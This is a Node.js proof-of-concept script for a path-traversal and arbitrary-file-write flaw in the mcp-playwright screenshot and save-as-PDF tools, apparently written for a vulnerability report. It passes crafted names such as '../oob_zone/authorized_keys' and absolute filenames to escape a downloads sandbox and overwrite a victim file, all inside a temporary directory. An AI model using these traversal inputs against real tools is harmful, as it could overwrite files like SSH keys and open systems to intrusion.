// PoC: Path traversal / arbitrary file write (CWE-22 / CWE-73) in
// executeautomation/mcp-playwright screenshot + save-as-pdf tools.
// Drives the target's OWN compiled ScreenshotTool and SaveAsPdfTool
// (dist/tools/browser/{screenshot,output}.js) with caller-controlled names/paths
// and shows files written OUTSIDE the intended downloads sandbox.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { chromium } from 'playwright';
import { ScreenshotTool } from './dist/tools/browser/screenshot.js';
import { SaveAsPdfTool } from './dist/tools/browser/output.js';

const base = fs.mkdtempSync(path.join(os.tmpdir(), 'pw-poc-'));
const sandbox = path.join(base, 'downloads');       // where the agent is "supposed" to write
const oob = path.join(base, 'oob_zone');            // out-of-bounds target
fs.mkdirSync(sandbox, { recursive: true });
fs.mkdirSync(oob, { recursive: true });
// A pre-existing victim file we will overwrite via traversal:
const victim = path.join(oob, 'authorized_keys');
fs.writeFileSync(victim, 'ORIGINAL-CONTENT-DO-NOT-TOUCH\n');
const victimBefore = fs.readFileSync(victim, 'utf8');

const browser = await chromium.launch({ executablePath: process.env.PW_CHROME || '/usr/bin/chromium', args: ['--no-sandbox'] });
const page = await browser.newPage();
await page.setContent('<html><body><h1>poc</h1></body></html>');
const ctx = { page, browser, server: { notification(){} } };

const out = { finding: "EPI-EXT-PW-PATHWRITE-001", target: "executeautomation/mcp-playwright :: src/tools/browser/screenshot.ts,output.ts", sandbox, oob };

// --- Attack A: screenshot name traversal escapes downloadsDir sandbox ---
{
  const tool = new ScreenshotTool(ctx.server);
  const evilName = "../oob_zone/planted_by_screenshot";
  const resp = await tool.execute({ name: evilName, downloadsDir: sandbox, storeBase64: false }, ctx);
  const landed = path.join(oob, `planted_by_screenshot-`); // prefix; timestamp appended
  const files = fs.readdirSync(oob).filter(f => f.startsWith('planted_by_screenshot-') && f.endsWith('.png'));
  out.attack_a_screenshot_name_traversal = {
    evilName, response: resp.content.map(c=>c.text).join(" | "),
    file_written_outside_sandbox: files.length > 0,
    escaped_path: files[0] ? path.join(oob, files[0]) : null
  };
}

// --- Attack B: SaveAsPdf absolute filename writes anywhere ---
{
  const tool = new SaveAsPdfTool(ctx.server);
  const absTarget = path.join(oob, 'planted_by_pdf.pdf');
  const resp = await tool.execute({ outputPath: sandbox, filename: absTarget }, ctx); // absolute filename overrides outputPath
  out.attack_b_pdf_absolute_filename = {
    absTarget, response: resp.content.map(c=>c.text).join(" | "),
    file_written_outside_sandbox: fs.existsSync(absTarget),
    bytes: fs.existsSync(absTarget) ? fs.statSync(absTarget).size : 0
  };
}

// --- Attack C: SaveAsPdf overwrites an existing victim file via traversal ---
{
  const tool = new SaveAsPdfTool(ctx.server);
  const resp = await tool.execute({ outputPath: sandbox, filename: "../oob_zone/authorized_keys" }, ctx);
  const after = fs.readFileSync(victim, 'utf8');
  out.attack_c_overwrite_victim = {
    victim, response: resp.content.map(c=>c.text).join(" | "),
    victim_before_first16: victimBefore.slice(0,16),
    victim_after_first16: after.slice(0,16),
    overwritten: after !== victimBefore
  };
}

out.verdict = (out.attack_a_screenshot_name_traversal.file_written_outside_sandbox
  && out.attack_b_pdf_absolute_filename.file_written_outside_sandbox
  && out.attack_c_overwrite_victim.overwritten) ? "VULNERABLE" : "partial-or-not-reproduced";

console.log(JSON.stringify(out, null, 2));
await browser.close();
fs.rmSync(base, { recursive: true, force: true });
